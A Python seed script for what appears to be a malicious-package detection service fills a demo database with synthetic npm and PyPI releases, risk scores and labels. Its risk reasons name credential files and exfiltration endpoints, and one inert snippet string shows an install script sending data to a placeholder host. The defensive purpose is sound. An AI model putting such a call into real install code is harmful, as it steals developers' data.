"""Seed a fresh local database with synthetic demo releases so `docker compose up` shows a populated UI.

Everything here is made up (names under the `pkgsentry-demo-` prefix, inert snippet text). It is not real
malware and is clearly labeled as seed data in metadata. Real data arrives as soon as the pollers run.
"""

import random
from datetime import UTC, datetime, timedelta

from psycopg.types.json import Jsonb

from pkgsentry_core import db

REASONS = [
    ("has_install_hook", "runs an install-time script (preinstall/install/postinstall)"),
    ("install_network", "makes network calls from install-time code"),
    ("n_exfil_endpoints", "contains webhook/tunnel/raw-IP endpoints"),
    ("n_credential_files", "references credential files (.npmrc, .aws, .git-credentials...)"),
    ("ts_lev", "name is 1 edit(s) from a popular package"),
    ("n_obfuscation", "contains obfuscation patterns"),
]


def main(n: int = 60) -> None:
    db.migrate()
    rnd = random.Random(7)
    now = datetime.now(UTC)
    with db.conn() as c:
        if c.execute("SELECT count(*) AS n FROM releases WHERE name LIKE 'pkgsentry-demo-%'").fetchone()["n"]:
            print("seed data already present")
            return
        for i in range(n):
            eco = "npm" if i % 3 else "pypi"
            risky = i % 7 == 0
            score = rnd.uniform(0.82, 0.99) if risky else rnd.uniform(0.0, 0.3)
            t = now - timedelta(minutes=5 * i)
            rid = c.execute(
                """INSERT INTO releases (ecosystem, name, version, published_at, discovered_at, metadata, status)
                   VALUES (%s, %s, %s, %s, %s, %s, 'scored') RETURNING id""",
                (
                    eco,
                    f"pkgsentry-demo-{i}",
                    f"1.0.{i}",
                    t - timedelta(seconds=40),
                    t,
                    Jsonb(
                        {
                            "seed": True,
                            "description": "synthetic demo release",
                            "maintainers": ["demo"],
                            "n_versions": 1,
                        }
                    ),
                ),
            ).fetchone()["id"]
            reasons = (
                [
                    {"feature": f, "text": txt, "weight": round(rnd.uniform(0.1, 0.9), 3)}
                    for f, txt in rnd.sample(REASONS, 3)
                ]
                if risky
                else []
            )
            snippets = (
                [
                    {
                        "file": "install.js",
                        "line": 3,
                        "category": "network",
                        "install": True,
                        "text": "https.get('https://example.invalid/collect?d=' + data)  // synthetic",
                    }
                ]
                if risky
                else []
            )
            c.execute(
                "INSERT INTO scores (release_id, score, model_version, reasons, scored_at) VALUES (%s, %s, 'seed', %s, %s)",
                (rid, score, Jsonb(reasons), t + timedelta(seconds=25)),
            )
            c.execute(
                "INSERT INTO features (release_id, features, snippets) VALUES (%s, %s, %s)",
                (rid, Jsonb({"seed": 1}), Jsonb(snippets)),
            )
            if risky and i % 2 == 0:
                c.execute(
                    "INSERT INTO labels (release_id, label, reviewer, note) VALUES (%s, 'malicious', 'seed', 'synthetic')",
                    (rid,),
                )
    print(f"seeded {n} synthetic releases")


if __name__ == "__main__":
    main()
